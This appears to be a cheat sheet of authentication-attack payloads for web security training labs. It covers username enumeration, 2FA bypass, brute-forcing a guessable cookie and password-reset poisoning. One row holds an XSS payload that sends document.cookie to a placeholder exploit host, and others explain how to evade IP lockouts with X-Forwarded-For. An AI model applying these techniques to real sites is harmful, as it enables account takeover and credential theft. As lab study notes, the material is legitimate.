# Authentication

[< Back to all topics](../README.md)

## Payloads

| Lab | Context / sink | Payload | Why it works |
|-----|----------------|---------|--------------|
| Username enumeration via different responses | login (Intruder usernames) | Grep `Invalid username` vs `Incorrect password` | Different message reveals valid usernames; then brute the password |
| 2FA simple bypass | after step-1 login | Navigate straight to `/my-account` after the 2FA prompt | 2FA page isn't enforced server-side |
| Password reset broken logic | `POST /forgot-password` | Change `username=victim` in the reset submit | Reset trusts a hidden/user-controlled username |
| Username enumeration via subtly different responses | login | Grep the tiny diff (e.g. trailing `.` in "Invalid username or password.") | Inconsistent error wording leaks validity |
| Username enumeration via response timing | login + `X-Forwarded-For` | Long password + watch response time; rotate `X-Forwarded-For` to dodge the IP lock | Valid users take longer (password actually checked) |
| Broken brute-force protection, IP block | login | Interleave one correct self-login every few attempts | Own successful login resets the failure counter |
| Brute-forcing a stay-logged-in cookie | `stay-logged-in` cookie | `base64(carlos:md5(pw))`; Intruder + payload-process MD5 → prefix `carlos:` → base64 | Cookie is a guessable formula, not a random token (200 vs 302) |
| Offline password cracking | stored XSS + non-HttpOnly cookie | `<script>fetch('https://EXPLOIT/?'+document.cookie)</script>` → decode → crack MD5 | XSS steals the cookie; unsalted MD5 cracks offline |
| Password reset poisoning via middleware | `POST /forgot-password`, `username=carlos` | Keep real `Host`, add `X-Forwarded-Host: EXPLOIT-SERVER` | Middleware trusts `X-Forwarded-Host` to build the reset URL; victim's token lands in your exploit log -> reset their password |

## Notes

- Enumeration: diff response text, status, and timing. `X-Forwarded-For` often resets per-IP rate limits.
- stay-logged-in cookie = `base64(user:md5(password))`; 200 (account page) vs 302 marks the hit.
